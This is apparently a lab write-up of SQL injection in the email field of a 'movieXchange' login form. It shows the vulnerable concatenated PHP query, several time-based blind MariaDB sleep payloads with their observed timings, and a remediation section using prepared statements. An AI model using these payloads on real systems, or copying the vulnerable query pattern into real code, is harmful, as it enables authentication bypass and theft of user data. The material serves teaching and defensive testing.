---
title: "SQL Injection in the movieXchange Login Form"
date: 2026-11-15
slug: "login"
categories: ["SQL Injection"]
author: "Bhagirath Saxena"
cover:
  image: "cover.jpg"
  alt: "The movieXchange login form"
  relative: true
ShowToc: true
TocOpen: false
---

**movieXchange** (a film-distribution and cinema-POS application, the `login` lab) exposes a login form whose `email` field is passed straight into a MariaDB query. That single mistake is enough for both error-based and time-based blind SQL injection — and from there, full authentication bypass and database exfiltration.

- **Target:** `https://login.pwnedbox.site/index.php?view=login`
- **Parameter:** `email` (POST body)
- **Database:** MariaDB

## The Vulnerability

The login handler builds its query by concatenating the submitted email directly into the SQL string:

```php:vulnerable
$email = $_POST['email'];
$password = $_POST['password'];

$sql = "SELECT * FROM users WHERE email = '$email' AND password = '$password'";
$result = mysqli_query($conn, $sql);
```

Because the value is never escaped or parameterized, a single quote breaks out of the string literal. The application then returns a **fatal MariaDB error** that leaks the database engine, the file path (`/opt/lampp/htdocs/subdomains/login/index.php`) and the failing line number.

## Steps to Reproduce

1. Open `https://login.pwnedbox.site/index.php?view=login`.
2. Submit a single quote in the email field to trigger the error:
   ```
   Email:    test@gmail.com'
   Password: anything
   ```
   The app throws a verbose SQL error, disclosing the DB type and server path.
3. In Burp Repeater, send a time-based payload in the `email` parameter:
   ```
   action=login&email=1'XOR(94102*if(now()=sysdate(),sleep(5),0))XOR'Z&password=anything
   ```
   The response is delayed by ~5 seconds — arbitrary SQL is executing.
4. Confirm with a 10-second delay:
   ```
   email=1'XOR(94102*if(now()=sysdate(),sleep(10),0))XOR'Z
   ```
   Observed response time: **10,408 ms**.
5. Prove arithmetic evaluation with a multiplied sleep:
   ```
   email='XOR(if(now()=sysdate(),sleep(5*5),0))OR'
   ```
   The request times out at the expected ~25 seconds.

## Proof of Concept

The injection was confirmed against the live lab — the verbose SQL error from a single quote, then the blind `SLEEP()` payloads timed in Burp Suite:

![Proof of concept](poc1.png)
![Proof of concept](poc2.png)
![Proof of concept](poc3.png)
![Proof of concept](poc4.png)

## Impact

- **Authentication bypass** — the login query can be manipulated to authenticate as any user, including admins, with no valid credentials.
- **Data exfiltration** — the full database (user credentials, PII, distribution records) can be dumped with blind techniques or `sqlmap`.
- **Credential theft** — password hashes from the `users` table can be extracted and cracked offline.
- **Information disclosure** — verbose errors expose internal server paths, lowering the bar for further attacks.

## Remediation

Use **prepared statements** so user input is always treated as data, never as SQL:

```php:secure
$stmt = $pdo->prepare("SELECT * FROM users WHERE email = ?");
$stmt->execute([$_POST['email']]);
$user = $stmt->fetch();

// Verify the password hash in PHP, not inside the SQL query.
if ($user && password_verify($_POST['password'], $user['password_hash'])) {
    // authenticated
}
```

Then harden the rest of the stack:

- **Validate input** — enforce a strict email format server-side before the value reaches the query.
- **Suppress errors** — set `display_errors = Off` in `php.ini` so stack traces never reach production.
- **Least privilege** — the application's DB account should hold only `SELECT/INSERT/UPDATE/DELETE`, never `FILE` or admin privileges.
